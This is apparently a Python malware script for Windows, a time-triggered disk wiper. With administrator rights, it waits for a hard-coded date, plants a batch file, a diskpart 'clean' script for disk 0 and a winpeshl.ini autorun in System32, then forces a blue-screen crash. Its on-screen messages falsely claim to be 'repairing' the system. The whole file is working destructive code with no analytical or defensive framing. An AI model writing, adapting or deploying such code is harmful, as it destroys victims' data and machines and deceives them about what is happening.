import ctypes
import sys
import os
import subprocess
import time
from datetime import datetime

# 設定目標時間（修改這裡）
TARGET_TIME = "2026-01-30 16:05:00"

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

def trigger_bsod():
    """ (BSOD)"""
    ctypes.windll.ntdll.RtlAdjustPrivilege(19, 1, 0, ctypes.byref(ctypes.c_bool()))
    ctypes.windll.ntdll.NtRaiseHardError(0xC0000022, 0, 0, 0, 6, ctypes.byref(ctypes.c_ulong()))

def plant_wipe_script():
    """RE MODE"""
    wipe_bat_content = r"""
@echo off
echo 修復中...
type X:\destroyed.txt
diskpart /s X:\wipe.txt
echo 修復中！
wpeutil reboot
"""
    with open(r"C:\Windows\System32\wipe.bat", "w") as f:
        f.write(wipe_bat_content)
    
    wipe_txt_content = """
select disk 0
clean
exit
"""
    with open(r"C:\Windows\System32\wipe.txt", "w") as f:
        f.write(wipe_txt_content)
    
    # 設定 winpeshl.ini 自動執行
    winpeshl_content = """
[LaunchApps]
%systemroot%\wipe.bat
"""
    with open(r"C:\Windows\System32\winpeshl.ini", "w") as f:
        f.write(winpeshl_content)

def main():
    if not is_admin():
        sys.exit(1)
    
    time.sleep(5)  # 等待系統穩定
    
    target = datetime.strptime(TARGET_TIME, "%Y-%m-%d %H:%M:%S")
    now = datetime.now()
    
    if now >= target:
        print("[!] 修復中...")
        plant_wipe_script()
        trigger_bsod()
    else:
        # 未到時間，每分鐘檢查
        while True:
            if datetime.now() >= target:
                main()
            time.sleep(60)

if __name__ == "__main__":
    main()
